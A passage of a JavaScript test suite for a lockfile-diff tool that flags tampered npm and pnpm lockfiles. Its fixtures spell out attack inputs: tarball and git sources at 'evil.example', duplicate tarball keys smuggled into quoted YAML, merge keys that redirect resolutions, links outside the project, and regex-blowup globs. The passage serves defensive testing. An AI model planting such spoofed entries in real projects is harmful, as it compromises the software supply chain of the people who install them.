  const before = write(path.join(dir, 'before', 'pnpm-lock.yaml'), base)
  const after = write(path.join(dir, 'after', 'pnpm-lock.yaml'), env + base)
  const r = await run('lockfile-diff.mjs', [before, after, '--verify-registry', '--registry', registry, '--cooldown-days', '7', '--format', 'json'])
  assert.equal(r.code, 3, r.stdout + r.stderr)
  has(JSON.parse(r.stdout), 'high cooldown-violation cfg@2.0.0')
})

test('the YAML reader scans quoted scalars as YAML does, and throws on a key twice, an anchor or an odd line break', async () => {
  const y = await import(pathToFileURL(path.join(SCRIPTS, 'lib', 'yaml.mjs')).href)
  // YAML (pnpm) reads tarball = the evil URL and the rest of the quoted text, integrity = the evil one
  const registryTgz = 'https://registry.npmjs.org/lodash/-/lodash-1.0.0.tgz'
  const resolution = `{tarball: "${EVIL_URL}?\\" z, tarball: ${registryTgz}, integrity: ${sri('lodash', '1.0.0')}, w: x", integrity: ${sri('evil', '1.0.0')}}`
  assert.deepEqual(y.parseYaml(`r: ${resolution}\n`, { numbers: false }).r, { tarball: `${EVIL_URL}?" z, tarball: ${registryTgz}, integrity: ${sri('lodash', '1.0.0')}, w: x`, integrity: sri('evil', '1.0.0') })
  assert.deepEqual(y.parseYaml(String.raw`a: "\x41\u00e9\t\\\"\/\N\_"` + "\nb: 'it''s # no comment'\nc: \"x # y\"  # a comment\nd: {e: 'f}, g', h: \"#\"}\n"),
    { a: 'A\u00e9\t\\"/\x85\xa0', b: "it's # no comment", c: 'x # y', d: { e: 'f}, g', h: '#' } })
  assert.deepEqual(Object.keys(y.parseYaml('__proto__: x\n')), ['__proto__'])
  for (const text of ['k: 1\nk: 2\n', 'r: {tarball: a, tarball: b}\n', "a:\n  k: 1\n  'k': 2\n", 'k: "\\q"\n', 'k: &a x\nj: *a\n', 'k: !!str x\n', 'k: a\rj: b\n', 'k: a\u2028j: b\n', "k: 'x' y\n", 'k: a: b\n', 'k: {a: b #c}\n', 'a:\n  ---\n  b: 1\n', 'a: |\n  x\n---\n  y\n'])
    assert.throws(() => y.parseYaml(text), /YAML/, JSON.stringify(text))
  // the gate reads the same lockfile as pnpm: the evil tarball, under the base's version
  const base = pnpmLodash('1.0.0', ['  lodash@1.0.0:', `    resolution: {integrity: ${sri('lodash', '1.0.0')}}`])
  const r = await pnpmDiff(base, pnpmLodash('1.0.0', ['  lodash@1.0.0:', `    resolution: ${resolution}`]))
  assert.equal(r.code, 3, r.stdout + r.stderr)
  has(r.report, 'high pnpm-explicit-tarball-or-git lodash@1.0.0', 'critical integrity-changed-same-version lodash@1.0.0')
  // a key twice in a lockfile: unreadable, never the first or the last one
  const twice = await pnpmDiff(base, pnpmLodash('1.0.0', ['  lodash@1.0.0:', `    resolution: {integrity: ${sri('lodash', '1.0.0')}}`, `    resolution: {integrity: ${sri('evil', '1.0.0')}, tarball: ${EVIL_URL}}`]))
  assert.equal(twice.code, 3, twice.stdout)
  assert.equal(twice.report.findings[0].code, 'lockfile-unreadable')
})

test('lockfile-diff takes the workspaces an npm link may point to from the base and package.json, never from the new lockfile', async () => {
  const deps = { dependencies: { lodash: '*' } }
  const base = { 'node_modules/lodash': entry('lodash', '1.0.0') }
  const vendored = { 'node_modules/lodash': { resolved: 'vendor/lodash', link: true }, 'vendor/lodash': { name: 'lodash', version: '2.0.0', hasInstallScript: true } }
  // the new lockfile declares a workspace of its own: its link is checked as a folder, the change refused
  const spoofed = await diffOf(npmLock(deps, base), npmLock({ ...deps, workspaces: ['vendor/*'] }, vendored))
  assert.equal(spoofed.code, 3, spoofed.stdout)
  has(spoofed.report, 'high resolved-off-registry lodash@2.0.0', 'high gains-install-script lodash@2.0.0', `high lockfile-workspaces-changed ${spoofed.report.after.file}`)
  // a pattern never reaches outside the project, "**" included, even unchanged from the base
  const all = { ...deps, workspaces: ['**'] }
  const out = await diffOf(npmLock(all, base), npmLock(all, { 'node_modules/lodash': { resolved: '../outside/lodash', link: true }, '../outside/lodash': { name: 'lodash', version: '2.0.0' } }))
  assert.equal(out.code, 3, out.stdout)
  has(out.report, 'high resolved-off-registry lodash@2.0.0')
  // brace globs, as npm reads them: a workspace linked under its own name is the project
  const braces = { dependencies: { app: '*' }, workspaces: ['{apps,packages}/*'] }
  const app = { 'node_modules/app': { resolved: 'apps/app', link: true }, 'apps/app': { name: 'app', version: '1.0.0' } }
  const b = await diffOf(npmLock(braces, {}), npmLock(braces, app))
  assert.equal(b.code, 0, b.stdout)
  assert.deepEqual(codes(b.report), ['warn new-workspace-link node_modules/app'])
  // the project's package.json, beside the new lockfile, must name the folder too, and agree with the lockfile
  const dir = tempDir('ws-package-json')
  write(path.join(dir, 'after', 'package.json'), { name: 'demo', version: '1.0.0', workspaces: ['packages/*'] })
  const after = write(path.join(dir, 'after', 'package-lock.json'), npmLock(braces, app))
  const r = await run('lockfile-diff.mjs', [write(path.join(dir, 'before.json'), npmLock(braces, {})), after, '--format', 'json'])
  assert.equal(r.code, 3, r.stdout)
  has(JSON.parse(r.stdout), 'high resolved-off-registry app@1.0.0', `high lockfile-workspaces-not-package-json ${after}`)
  const m = lockfiles.workspaceMatcher(['packages/*', 'tools/**', '{apps,libs}/{web,api}', '!packages/secret', 'p/[ab]'])
  for (const yes of ['packages/a', './packages/a', 'tools', 'tools/x/y', 'apps/web', 'libs/api']) assert.equal(m(yes), true, yes)
  for (const no of ['packages/secret', 'packages/.hidden', '../packages/a', 'packages/../x', 'packages/a/b', 'apps/other', '/abs', 'C:/x', 'packages\\a', 'p/a', '', '.']) assert.equal(m(no), false, no)
  assert.equal(lockfiles.workspaceMatcher(['packages/*'], ['apps/*'])('packages/a'), false)
})

// a pnpm-lock v9 with its importer, packages and snapshots sections, each given as lines
const pnpmLock = ({ importer = ['      lodash:', "        specifier: '*'", '        version: 1.0.0'], packages = ['  lodash@1.0.0:', `    resolution: {integrity: ${sri('lodash', '1.0.0')}}`], snapshots = ['  lodash@1.0.0: {}'] } = {}) =>
  ["lockfileVersion: '9.0'", '', 'importers:', '', '  .:', '    dependencies:', ...importer, '', 'packages:', '', ...packages, '', 'snapshots:', '', ...snapshots, ''].join('\n')

test('the YAML reader refuses a merge key, and a plain key or value js-yaml reads as something else', async () => {
  const y = await import(pathToFileURL(path.join(SCRIPTS, 'lib', 'yaml.mjs')).href)
  // js-yaml (pnpm) merges "<<": the resolution would be a directory, the version a link
  for (const text of ['<<: {a: 1}\n', 'a:\n  b: 1\n  <<: {type: directory, directory: x}\n', 'a: {b: 1, <<: {c: 2}}\n', 'a:\n  <<   : {c: 2}\n', 'a: [{<<: {c: 2}}]\n'])
    assert.throws(() => y.parseYaml(text, { numbers: false }), /merge key/, JSON.stringify(text))
  assert.deepEqual(y.parseYaml("'<<': 1\nb: {\"<<\": x}\nc: <<\n"), { '<<': 1, b: { '<<': 'x' }, c: '<<' })
  // keys js-yaml turns into other text, values it reads as another number or a date
  for (const text of ['~: 1\n', '1.0: x\n', 'True: x\n', 'a: {NULL: 1}\n', '-0: x\n', 'a: 0x10\n', 'a: 1e3\n', 'a: +1\n', 'a: .5\n', 'a: .inf\n', 'a: 2024-01-01\n', 'a: [1_000]\n'])
    assert.throws(() => y.parseYaml(text, { numbers: false }), /YAML/, JSON.stringify(text))
  assert.deepEqual(y.parseYaml('a: Null\nb: TRUE\nc: False\nnull: 1\n1440: 2\nd: 1.0.0\n'), { a: null, b: true, c: false, null: 1, 1440: 2, d: '1.0.0' })
  // in a lockfile: unreadable, never read without the merged mapping
  const base = pnpmLock()
  const merged = await pnpmDiff(base, pnpmLock({ packages: ['  lodash@1.0.0:', '    resolution:', `      integrity: ${sri('lodash', '1.0.0')}`, '      <<: {type: directory, directory: vendor/lodash}'] }))
  assert.equal(merged.code, 3, merged.stdout)
  assert.equal(merged.report.findings[0].code, 'lockfile-unreadable')
})

test('the YAML reader reads block scalars as js-yaml does: chomping, indentation indicator, folding, deeper blank lines', async () => {
  const y = await import(pathToFileURL(path.join(SCRIPTS, 'lib', 'yaml.mjs')).href)
  // each expected value is js-yaml's (4.x, pnpm's reader)
  const long = 'w '.repeat(600) + 'end'
  for (const [text, value] of [
    ['a: |-\n  x\n   \n', { a: 'x\n ' }],
    ['a: |+\n  x\n\n\n', { a: 'x\n\n\n' }],
    ['a: |+\n  x\n\nb: 1\n', { a: 'x\n\n', b: 1 }],
    ['a: |+\n  x', { a: 'x\n' }],
    ['a: |2-\n   x\n  y\n', { a: ' x\ny' }],
    ['a: |-2\n    x\n', { a: '  x' }],
    ['p:\n  d: |4-\n        x\n      y\n', { p: { d: '  x\ny' } }],
    ['- |1\n  x\n- y\n', [' x\n', 'y']],
    ['a: >-\n  x\n  y\n\n  z\n   w\n  v\n', { a: 'x y\nz\n w\nv' }],
    ['a: >\n\n  x\n', { a: '\nx\n' }],
    [`d: >-\n  ${long}\n\n  next\n`, { d: `${long}\nnext` }],
    ['a: |\n  x\n\n  # c\n', { a: 'x\n\n# c\n' }],
    ['a: |  # c\nb: 1\n', { a: '', b: 1 }],
  ]) assert.deepEqual(y.parseYaml(text), value, JSON.stringify(text))
  // what js-yaml refuses, or ends where the enclosing block cannot go on: thrown
  for (const text of ['a: |0\n  x\n', 'a: |#\n  x\n', 'a: |++\n  x\n', 'a: |\n    \n  x\n', 'a: |2\n  x\n y\n', 'k:\n  a: |+\n    x\n  \t\n  b: 1\n'])
    assert.throws(() => y.parseYaml(text), /YAML/, JSON.stringify(text))
  // a lockfile as pnpm writes it (keep chomping, an indentation indicator) passes
  const base = pnpmLock()
  const legit = await pnpmDiff(base, pnpmLock({ packages: ['  lodash@1.0.0:', `    resolution: {integrity: ${sri('lodash', '1.0.0')}}`, '    deprecated: |2+', '        leading spaces', '      kept'] }))
  assert.equal(legit.code, 0, legit.stdout + legit.stderr)
  assert.equal(lockfiles.readLockfile(legit.after).pkgs.get('lodash@1.0.0').deprecated, '  leading spaces\nkept\n\n')
})

test('lockfile-diff names a link to a new workspace folder, and never takes a folder under node_modules for a workspace', async () => {
  const ws = { workspaces: ['packages/**'], dependencies: { lodash: '*' } }
  const base = npmLock(ws, { 'node_modules/lodash': entry('lodash', '1.0.0') })
  // a registry dependency replaced by a new workspace folder of the same name: the project's code, named in a warn
  const r = await diffOf(base, npmLock(ws, { 'node_modules/lodash': { resolved: 'packages/lodash', link: true }, 'packages/lodash': { name: 'lodash', version: '2.0.0' } }))
  assert.equal(r.code, 0, r.stdout)
  assert.deepEqual(codes(r.report), ['warn new-workspace-link node_modules/lodash'])
  assert.match(r.report.findings[0].detail, /packages\/lodash/)
  // npm skips node_modules in workspace globs: such a link is a folder, checked
  const nm = await diffOf(base, npmLock(ws, { 'node_modules/lodash': { resolved: 'packages/x/node_modules/lodash', link: true }, 'packages/x/node_modules/lodash': { name: 'lodash', version: '2.0.0', hasInstallScript: true } }))
  assert.equal(nm.code, 3, nm.stdout)
  has(nm.report, 'high resolved-off-registry lodash@2.0.0')
  assert.equal(lockfiles.workspaceMatcher(['**'])('a/node_modules/b'), false)
})

test('the YAML reader and the workspace matcher take linear time on what an attacker writes', { timeout: 30_000 }, async () => {
  const y = await import(pathToFileURL(path.join(SCRIPTS, 'lib', 'yaml.mjs')).href)
  const timed = (what, f) => { const t = Date.now(); f(); const ms = Date.now() - t; assert.ok(ms < 3000, `${what}: ${ms} ms`) }
  // a long run of spaces before a plain value's end (the comment strip was quadratic), a scalar over 200k lines
  timed('spaces', () => assert.equal(y.parseYaml('a: b' + ' '.repeat(300_000) + 'c\n').a, 'b' + ' '.repeat(300_000) + 'c'))
  timed('continuation', () => assert.equal(y.parseYaml('a: x\n' + '  y\n'.repeat(200_000)).a.length, 400_001))
  timed('block scalar', () => assert.equal(y.parseYaml('a: >\n' + '  x\n'.repeat(200_000)).a.length, 400_000))
  // globs that made a backtracking regex or recursion exponential, and a brace pattern of 2^26 expansions
  timed('stars', () => assert.equal(lockfiles.workspaceMatcher(['packages/' + 'a*'.repeat(25) + 'b'])('packages/' + 'a'.repeat(40)), false))
  timed('globstars', () => assert.equal(lockfiles.workspaceMatcher(['**/'.repeat(12) + 'zz'])(Array(40).fill('a').join('/')), false))
  timed('braces', () => assert.equal(lockfiles.workspaceMatcher(['packages/' + '{a,b}'.repeat(26)])('packages/' + 'ab'.repeat(13)), false))
  assert.equal(lockfiles.workspaceMatcher(['**/'.repeat(3) + 'z*z'])('a/b/zaz'), true)
})

// ---- lockfile-diff: links, gaps and the project's package.json

// lockfile-diff on two lockfiles, the new one beside the project's package.json when one is given
const projectDiff = async (kind, beforeLock, afterLock, packageJson) => {
  const dir = tempDir('project')
  const file = kind === 'pnpm' ? 'pnpm-lock.yaml' : 'package-lock.json'
  const after = write(path.join(dir, 'after', file), afterLock)
  if (packageJson !== undefined) write(path.join(dir, 'after', 'package.json'), packageJson)
  const r = await run('lockfile-diff.mjs', [write(path.join(dir, 'before', file), beforeLock), after, '--format', 'json'])
  return { ...r, after, report: r.stdout ? JSON.parse(r.stdout) : null }
}
const lodashTo = version => ['      lodash:', "        specifier: '*'", `        version: ${version}`]

test('lockfile-diff refuses a pnpm link to a folder no importer of the base is in, and always one leaving the project', async () => {
  const base = pnpmLock()
  // a registry dependency moved to a folder the change brings: installed as is, never checked
  const vendored = pnpmLock({ importer: lodashTo('link:vendor/lodash') })
  const folder = await pnpmDiff(base, vendored)
  assert.equal(folder.code, 3, folder.stdout)
  has(folder.report, 'high link-not-workspace .>lodash')
  // another importer's link, resolved from that importer ("packages/x" + "../../evil" is "evil", no importer)
  const other = await pnpmDiff(base, pnpmLock({ importer: [...lodashTo('1.0.0'), '  packages/x:', '    dependencies:', '      evil:', '        specifier: link:../../evil', '        version: link:../../evil'] }))
  assert.equal(other.code, 3, other.stdout)
  has(other.report, 'high link-not-workspace packages/x>evil')
  // out of the project: high, unchanged or not
  const outside = pnpmLock({ importer: lodashTo('link:../outside') })
  for (const before of [base, outside]) {
    const out = await pnpmDiff(before, outside)
    assert.equal(out.code, 3, out.stdout)
    has(out.report, 'high link-outside-project .>lodash')
  }
  // a locked package's own dependency written as a link: pnpm installs that folder too
  for (const field of ['dependencies', 'optionalDependencies']) {
    for (const [rel, code] of [['../evil-folder', 'link-outside-project'], ['vendor/evil', 'link-not-workspace']]) {
      const inSnapshot = await pnpmDiff(base, pnpmLock({ snapshots: ['  lodash@1.0.0:', `    ${field}:`, `      evil: link:${rel}`] }))
      assert.equal(inSnapshot.code, 3, inSnapshot.stdout)
      has(inSnapshot.report, `high ${code} lodash@1.0.0>evil`)
    }
  }
  // the same in a `packages` entry, where lockfile v6 keeps a package's dependencies
  const inPackages = await pnpmDiff(base, pnpmLock({ packages: ['  lodash@1.0.0:', `    resolution: {integrity: ${sri('lodash', '1.0.0')}}`, '    dependencies:', '      evil: link:vendor/evil'] }))
  assert.equal(inPackages.code, 3, inPackages.stdout)
  has(inPackages.report, 'high link-not-workspace lodash@1.0.0>evil')
  // a snapshot's link the base had stays the base's when the peers' suffix of its key moves
  const linked = suffix => pnpmLock({ snapshots: [`  lodash@1.0.0${suffix}:`, '    dependencies:', '      helper: link:vendor/helper'] })
  const moved = await pnpmDiff(linked('(x@1.0.0)'), linked('(x@1.1.0)'))
  assert.equal(moved.code, 0, moved.stdout)
  assert.deepEqual(codes(moved.report).filter(c => c.includes('link')), [])
  // an importer of the base named as a snapshot vouches for no link of that snapshot
  const named = extra => pnpmLock({ importer: [...lodashTo('1.0.0'), '  lodash@1.0.0:', '    dependencies:', '      evil:', '        specifier: link:vendor/evil', '        version: link:vendor/evil'], ...extra })
  const homonym = await pnpmDiff(named({}), named({ snapshots: ['  lodash@1.0.0:', '    dependencies:', '      evil: link:vendor/evil'] }))
  assert.equal(homonym.code, 3, homonym.stdout)
  has(homonym.report, 'high link-not-workspace lodash@1.0.0>evil')
  // two keys of one name@version: both are read, and they disagree
  const twoKeys = await pnpmDiff(base, pnpmLock({ packages: ['  lodash@1.0.0:', `    resolution: {integrity: ${sri('evil', '1.0.0')}}`, '  lodash@1.0.0(x@1):', `    resolution: {integrity: ${sri('lodash', '1.0.0')}}`] }))
  assert.equal(twoKeys.code, 3, twoKeys.stdout)
  has(twoKeys.report, 'critical integrity-conflict-inside-lockfile lodash@1.0.0')
  // a link to an importer of the base is the project: a warn when new, nothing when unchanged
  const ws = pnpmLock({ importer: [...lodashTo('1.0.0'), '  packages/local: {}'] })
  const toWs = pnpmLock({ importer: [...lodashTo('1.0.0'), '      local:', '        specifier: workspace:*', '        version: link:packages/local', '  packages/local: {}'] })
  const fresh = await pnpmDiff(ws, toWs)
  assert.equal(fresh.code, 0, fresh.stdout)
  assert.deepEqual(codes(fresh.report).filter(c => !c.startsWith('info')), ['warn new-workspace-link .>local'])
  const same = await pnpmDiff(toWs, toWs)
  assert.deepEqual(codes(same.report).filter(c => !c.startsWith('info')), [])
  // an importer the new lockfile adds vouches for nothing
  const selfVouched = await pnpmDiff(base, pnpmLock({ importer: [...lodashTo('link:vendor/lodash'), '  vendor/lodash: {}'] }))
  has(selfVouched.report, 'high link-not-workspace .>lodash')
  // an unchanged link to a folder: listed once, as information
  const kept = await pnpmDiff(vendored, vendored)
  assert.equal(kept.code, 0, kept.stdout)
  has(kept.report, `info preexisting-off-registry ${kept.after}`)
})

test('lockfile-diff refuses an npm lockfile beside a package.json that is no object', async () => {
  const two = npmLock({ dependencies: { lodash: '*', a: '*' } }, { 'node_modules/lodash': entry('lodash', '1.0.0'), 'node_modules/a': entry('a', '1.0.0') })
  const npmNotObject = await projectDiff('npm', two, two, 'null')
  assert.equal(npmNotObject.code, 3, npmNotObject.stdout)
  has(npmNotObject.report, `high lockfile-workspaces-not-package-json ${npmNotObject.after}`)
})

// ---- what lockfile-diff leaves to the package manager: a lockfile that is not consistent

// lockfile-diff checks what a lockfile downloads or links, not that it locks what package.json and its own entries
// ask for: the frozen install that follows every check says so (docs adr/0014). These two tests hold that promise
// to the package manager installed here: it refuses each lockfile, and installs nothing from it.
async function frozenInstall(pm, dir, reg = registry, env = {}) {
  const store = path.join(root, 'pnpm-store')
  const cmd = pm === 'npm' ? 'npm ci --ignore-scripts --no-audit' : `pnpm install --frozen-lockfile --ignore-scripts --registry=${reg} --store-dir "${store}"`
  const done = await new Promise(resolve => execFile(cmd, { cwd: dir, env: { ...npmEnv(reg), CI: 'true', ...env }, encoding: 'utf8', shell: true, timeout: 120_000 }, (e, stdout, stderr) => resolve({ code: e ? (typeof e.code === 'number' ? e.code : 1) : 0, text: stdout + stderr })))
  return { ...done, installed: fs.existsSync(path.join(dir, 'node_modules', 'alpha', 'package.json')) || fs.existsSync(path.join(dir, 'node_modules', 'beta', 'package.json')) }
}

async function frozenProject(pm, reg = registry) {
  serve(
    published('beta', { '1.0.0': { age: 300 }, '2.0.0': { age: 200 } }, reg),
    published('alpha', { '1.0.0': { age: 300, deps: { beta: '^1.0.0' } }, '2.0.0': { age: 200, deps: { beta: '^1.0.0' } } }, reg),
  )
  const base = tempDir(`frozen-${pm}`)
  write(path.join(base, 'package.json'), { name: 'demo', version: '1.0.0', dependencies: { alpha: '^1.0.0' } })
  if (pm === 'npm') await npm(base, 'install --package-lock-only --ignore-scripts --no-audit', reg)
  else await execFileP(`pnpm install --lockfile-only --ignore-scripts --registry=${reg}`, { cwd: base, env: { ...npmEnv(reg), CI: 'true' }, encoding: 'utf8', shell: true, timeout: 120_000 })
  // a copy of the project with one edit, then the frozen install's verdict on it
  return async (edit, env) => {
    const dir = tempDir(`frozen-${pm}-case`)
    fs.cpSync(base, dir, { recursive: true })
    edit(dir)
    return { base, dir, ...await frozenInstall(pm, dir, reg, env) }
  }
}

// the refusal is the one of a lockfile out of step, not a failure of the test's own set-up
const INCONSISTENT = /EUSAGE|ERR_PNPM_(OUTDATED_LOCKFILE|LOCKFILE_CONFIG_MISMATCH|LOCKFILE_MISSING_DEPENDENCY)/
const editJson = (file, change) => dir => { const value = JSON.parse(fs.readFileSync(path.join(dir, file), 'utf8')); change(value); write(path.join(dir, file), value) }

test('npm ci refuses a lockfile that is not consistent with package.json or with itself, and installs nothing', { timeout: 300_000 }, async () => {
  const verdict = await frozenProject('npm')
  const untouched = await verdict(() => {})
  assert.equal(untouched.code, 0, untouched.text)
  assert.equal(untouched.installed, true)
  const cases = {
    'a root range package.json alone moved': editJson('package.json', p => { p.dependencies.alpha = '^2.0.0' }),
    'a dependency package.json alone added': editJson('package.json', p => { p.dependencies.beta = '^2.0.0' }),
    'overrides package.json alone added': editJson('package.json', p => { p.overrides = { beta: '2.0.0' } }),
    'a range its locked version does not satisfy': editJson('package-lock.json', l => { l.packages['node_modules/alpha'].dependencies.beta = '^2.0.0' }),
    'a dependency with no entry': editJson('package-lock.json', l => { delete l.packages['node_modules/beta'] }),
    'a root dependency with no entry': editJson('package-lock.json', l => { delete l.packages['node_modules/alpha'] }),
  }
  for (const [what, edit] of Object.entries(cases)) {
    const r = await verdict(edit)
    assert.match(r.text, INCONSISTENT, `${what}: refused for another reason: ${r.text}`)
    assert.notEqual(r.code, 0, `${what}: ${r.text}`)
    assert.equal(r.installed, false, `${what}: something was installed`)
  }
})

test('pnpm install --frozen-lockfile refuses a lockfile that is not consistent, and installs nothing', { timeout: 300_000 }, async t => {
  if (spawnSync('pnpm --version', { shell: true, encoding: 'utf8' }).status !== 0) return t.skip('pnpm not found')
  const verdict = await frozenProject('pnpm')
  const untouched = await verdict(() => {})
  assert.equal(untouched.code, 0, untouched.text)
  assert.equal(untouched.installed, true)
  const editLock = change => dir => {
    const file = path.join(dir, 'pnpm-lock.yaml'), text = fs.readFileSync(file, 'utf8'), next = change(text)
    assert.notEqual(next, text, 'the lockfile edit changed nothing')
    write(file, next)
  }
  const cases = {
    'a root range package.json alone moved': editJson('package.json', p => { p.dependencies.alpha = '^2.0.0' }),
    'a dependency package.json alone added': editJson('package.json', p => { p.dependencies.beta = '^2.0.0' }),
    'overrides pnpm-workspace.yaml alone added': dir => { write(path.join(dir, 'pnpm-workspace.yaml'), 'overrides:\n  beta: 2.0.0\n') },
    'an importer version with no entry': editLock(text => text.replace(/(alpha:\n\s+specifier: \^1\.0\.0\n\s+version: )1\.0\.0/, '$12.0.0')),
    'a snapshot dependency with no entry': editLock(text => text.replace(/(dependencies:\n\s+beta: )1\.0\.0/, '$12.0.0')),
    'a specifier that is not package.json\'s': editLock(text => text.replace('specifier: ^1.0.0', 'specifier: ^2.0.0')),
  }
  for (const [what, edit] of Object.entries(cases)) {
    const r = await verdict(edit)
    assert.match(r.text, INCONSISTENT, `${what}: refused for another reason: ${r.text}`)
    assert.notEqual(r.code, 0, `${what}: ${r.text}`)
    assert.equal(r.installed, false, `${what}: something was installed`)
  }
})

// The other half of the promise: where lockfile-diff finds nothing, npm ci asks the registry for nothing but the
// tarballs the lockfile's entries name, the ones that were checked. A dependency asked for otherwise than its entry
// was resolved (another name, a tag, another range) is not resolved again.
test('npm ci fetches only what the entries name of a lockfile lockfile-diff passes', { timeout: 300_000 }, async t => {
  // over HTTPS: an entry resolved over http does not pass
  if (!secureRegistry) return t.skip('openssl not found: no HTTPS registry')
  const verdict = await frozenProject('npm', secureRegistry)
  const cases = {
    'the lockfile npm wrote': () => {},
    'a dependency asked for under another name': editJson('package-lock.json', l => { l.packages['node_modules/alpha'].dependencies.beta = 'npm:gamma@1.0.0' }),
    'a dependency asked for by tag': editJson('package-lock.json', l => { l.packages['node_modules/alpha'].dependencies.beta = 'latest' }),
    'a root range written another way in package.json': editJson('package.json', p => { p.dependencies.alpha = '1.x' }),
  }
  let n = 0
  for (const [what, edit] of Object.entries(cases)) {
    asked.length = 0
    // a cache of its own: a tarball npm already holds is not asked for
    const r = await verdict(edit, { npm_config_cache: path.join(root, `npm-cache-fetch-${n++}`) })
    const requests = [...asked]
    const lock = JSON.parse(fs.readFileSync(path.join(r.dir, 'package-lock.json'), 'utf8'))
    const gate = await run('lockfile-diff.mjs', [path.join(r.base, 'package-lock.json'), path.join(r.dir, 'package-lock.json'), '--verify-registry', '--registry', secureRegistry, '--format', 'json'], root, { ...process.env, NODE_EXTRA_CA_CERTS: certFile })
    assert.equal(gate.code, 0, `${what}: ${gate.stdout}`)
    assert.equal(r.code, 0, `${what}: ${r.text}`)
    assert.equal(r.installed, true, what)
    const named = Object.values(lock.packages).filter(e => e.resolved).map(e => new URL(e.resolved).pathname).sort()
    assert.deepEqual(requests.sort(), named, what)
  }
})

test('lockfile-diff refuses a dependency newly asked for from elsewhere than the registry, by the lockfile or by package.json', async () => {
  const lodash = { 'node_modules/lodash': entry('lodash', '1.0.0') }
  const withA = (spec, version = '1.0.0') => npmLock({ dependencies: { a: '*' } }, { 'node_modules/a': entry('a', version, { dependencies: { lodash: spec } }), ...lodash })
  const offRegistry = report => codes(report).filter(c => / dependency-spec-off-registry /.test(c))
  // the entry stays the registry's lodash 1.0.0: only the spec says where npm would go at install
  for (const spec of ['https://evil.example/lodash-1.0.0.tgz', 'github:evil/lodash', 'evil/lodash', 'git+ssh://git@evil.example/lodash.git', 'file:../lodash', './lodash', 'lodash-1.0.0.tgz', 'npm:lodash@https://evil.example/x.tgz', ['^1.0.0']]) {
    const r = await diffOf(withA('^1.0.0'), withA(spec))
    assert.equal(r.code, 3, `${JSON.stringify(spec)}: ${r.stdout}`)
    assert.deepEqual(offRegistry(r.report), ['high dependency-spec-off-registry a>lodash'], JSON.stringify(spec))
  }
  // the registry, however it is asked: a range, a tag, another name
  for (const spec of ['^1.0.0', '*', '', 'latest', '>=1.0.0 <2.0.0', '1.x || 2.x', 'npm:lodash@^1.0.0', 'npm:@scope/lodash@latest', 'npm:lodash']) {
    const r = await diffOf(withA('^1.0.0'), withA(spec))
    assert.deepEqual(offRegistry(r.report), [], spec)
  }
  // asked by the root, by a workspace folder
  const url = 'https://evil.example/lodash-1.0.0.tgz'
  const root = await diffOf(npmLock({ dependencies: { lodash: '*' } }, lodash), npmLock({ dependencies: { lodash: url } }, lodash))
  assert.deepEqual(offRegistry(root.report), ['high dependency-spec-off-registry .>lodash'])
  const ws = spec => npmLock({ workspaces: ['packages/*'] }, { 'node_modules/w': { resolved: 'packages/w', link: true }, 'packages/w': { name: 'w', version: '1.0.0', peerDependencies: { lodash: spec } }, ...lodash })
  assert.deepEqual(offRegistry((await diffOf(ws('*'), ws(url))).report), ['high dependency-spec-off-registry packages/w>lodash'])
  // already asked so in the base lockfile, by the same requester at whatever version: the project's choice
  assert.deepEqual(offRegistry((await diffOf(withA(url), withA(url))).report), [])
  assert.deepEqual(offRegistry((await diffOf(withA(url), withA(url, '1.1.0'))).report), [])
  // the package.json beside the new lockfile, which npm reads for the root
  const both = withA('^1.0.0')
  const json = await projectDiff('npm', both, both, { name: 'demo', dependencies: { a: '*', lodash: url } })
  assert.equal(json.code, 3, json.stdout)
  assert.deepEqual(offRegistry(json.report), ['high dependency-spec-off-registry package.json>lodash'])
})

test('lockfile-diff says, without refusing, a source off the registry that package.json overrides or a workspace package.json name', async () => {
  const url = 'https://evil.example/lodash-1.0.0.tgz'
  const lock = npmLock({ workspaces: ['packages/*'], dependencies: { lodash: '*' } }, { 'node_modules/w': { resolved: 'packages/w', link: true }, 'packages/w': { name: 'w', version: '1.0.0', dependencies: { lodash: '*' } }, 'node_modules/lodash': entry('lodash', '1.0.0') })
  const said = report => codes(report).filter(c => / package-json-source-off-registry /.test(c))
  const project = async (packageJson, workspaceJson) => {
    const dir = tempDir('limit')
    write(path.join(dir, 'after', 'package.json'), { name: 'demo', workspaces: ['packages/*'], dependencies: { lodash: '*' }, ...packageJson })
    if (workspaceJson) write(path.join(dir, 'after', 'packages', 'w', 'package.json'), workspaceJson)
    const r = await run('lockfile-diff.mjs', [write(path.join(dir, 'before.json'), lock), write(path.join(dir, 'after', 'package-lock.json'), lock), '--format', 'json'])
    return { ...r, report: JSON.parse(r.stdout) }
  }
  // overrides, at any depth; a version, a range or a reference to the root's own dependency is the registry
  const overridden = await project({ overrides: { lodash: url, a: { '.': '1.0.0', b: 'github:evil/b' }, c: '^2.0.0', d: '$lodash' } })
  assert.equal(overridden.code, 0, overridden.stdout)
  assert.deepEqual(said(overridden.report), ['warn package-json-source-off-registry package.json>overrides>lodash', 'warn package-json-source-off-registry package.json>overrides>a>b'])
  // a workspace's own package.json, where its entry in the lockfile asks the registry
  const workspace = await project({}, { name: 'w', version: '1.0.0', dependencies: { lodash: url } })
  assert.equal(workspace.code, 0, workspace.stdout)
  assert.deepEqual(said(workspace.report), ['warn package-json-source-off-registry packages/w/package.json>lodash'])
  // nothing to say of a project that names the registry only
  assert.deepEqual(said((await project({ overrides: { lodash: '1.0.0' } }, { name: 'w', version: '1.0.0', dependencies: { lodash: '*' } })).report), [])
})

test('lockfile-diff refuses an integrity that is not a string', async () => {
  const lodash = sri('lodash', '1.0.0')
  const listed = await pnpmDiff(pnpmLock(), pnpmLock({ packages: ['  lodash@1.0.0:', `    resolution: {integrity: [${lodash}]}`] }))
  assert.equal(listed.code, 3, listed.stdout)
  has(listed.report, 'high integrity-not-a-string lodash@1.0.0')
  const npm = await diffOf(npmLock({ dependencies: { lodash: '*' } }, { 'node_modules/lodash': entry('lodash', '1.0.0') }), npmLock({ dependencies: { lodash: '*' } }, { 'node_modules/lodash': entry('lodash', '1.0.0', { integrity: [lodash] }) }))
  assert.equal(npm.code, 3, npm.stdout)
  has(npm.report, 'high integrity-not-a-string lodash@1.0.0')
})

test('the YAML reader refuses lines after a value its comment ended, and blocks nested too deep', async () => {
  const y = await import(pathToFileURL(path.join(SCRIPTS, 'lib', 'yaml.mjs')).href)
  // js-yaml refuses them; read as text, they would hide what follows
  for (const text of ['a: v # c\n  more\n', '- v # c\n  more\n', 'a:\n  b: x #\n    y\n'])
    assert.throws(() => y.parseYaml(text), /YAML/, JSON.stringify(text))
